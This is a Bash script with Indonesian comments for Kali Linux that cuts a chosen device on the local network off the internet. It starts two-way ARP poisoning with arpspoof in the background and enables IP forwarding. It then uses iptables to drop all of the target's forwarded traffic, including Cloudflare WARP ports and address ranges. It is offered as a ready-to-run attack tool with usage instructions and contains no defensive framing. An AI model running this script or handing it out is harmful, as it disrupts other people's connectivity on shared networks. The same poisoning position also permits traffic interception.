#!/bin/bash
# bash, blok_ip.sh, Kali Linux, root
# Blokir total 1 IP target (TikTok/IG/FB/WA/YT/ML/FF + WARP)
# Pemakaian: sudo bash blok_ip.sh <IP_TARGET> [interface]

set -e

TARGET="$1"
IFACE="${2:-wlan0}"
GW=$(ip route | awk '/default/ {print $3; exit}')

if [ -z "$TARGET" ]; then
    echo "Pakai: sudo bash $0 <IP_TARGET> [interface]"
    echo "Contoh: sudo bash $0 192.168.18.201 wlan0"
    exit 1
fi

if [ -z "$GW" ]; then
    echo "[!] Gateway tidak terdeteksi. Cek 'ip route | grep default'"
    exit 1
fi

if [ "$(id -u)" -ne 0 ]; then
    echo "[!] Jalankan sebagai root: sudo bash $0 $*"
    exit 1
fi

echo "[*] Target : $TARGET"
echo "[*] Gateway: $GW"
echo "[*] Iface  : $IFACE"

# 1. Bersihkan aturan lama
iptables -F FORWARD
iptables -P FORWARD ACCEPT
ip6tables -P FORWARD DROP 2>/dev/null || true

# 2. Forward IPv4 aktif, IPv6 mati
sysctl -w net.ipv4.ip_forward=1 >/dev/null
sysctl -w net.ipv6.conf.all.disable_ipv6=1 >/dev/null
sysctl -w net.ipv6.conf.default.disable_ipv6=1 >/dev/null
sysctl -w "net.ipv6.conf.${IFACE}.disable_ipv6=1" >/dev/null 2>&1 || true

# 3. Drop total target (semua protokol, semua port)
iptables -I FORWARD -s "$TARGET" -j DROP
iptables -I FORWARD -d "$TARGET" -j DROP

# 4. Drop khusus WARP Cloudflare
iptables -I FORWARD -s "$TARGET" -p udp --dport 2408 -j DROP
iptables -I FORWARD -s "$TARGET" -p udp --dport 500  -j DROP
iptables -I FORWARD -s "$TARGET" -p udp --dport 4500 -j DROP
iptables -I FORWARD -s "$TARGET" -d 162.159.192.0/24 -j DROP
iptables -I FORWARD -s "$TARGET" -d 162.159.193.0/24 -j DROP

# 5. ARP poison dua arah di background
pkill arpspoof 2>/dev/null || true
arpspoof -i "$IFACE" -t "$TARGET" "$GW" >/dev/null 2>&1 &
arpspoof -i "$IFACE" -t "$GW" "$TARGET" >/dev/null 2>&1 &

sleep 1
echo "[*] ARP poison jalan di background (PID: $(pgrep -d, arpspoof 2>/dev/null || echo '-')))"
echo "[*] Aturan FORWARD:"
iptables -L FORWARD -n -v --line-numbers

echo ""
echo "[+] Selesai. Target $TARGET seharusnya mati total."
echo "[+] Stop semua: sudo pkill arpspoof && sudo iptables -F FORWARD"
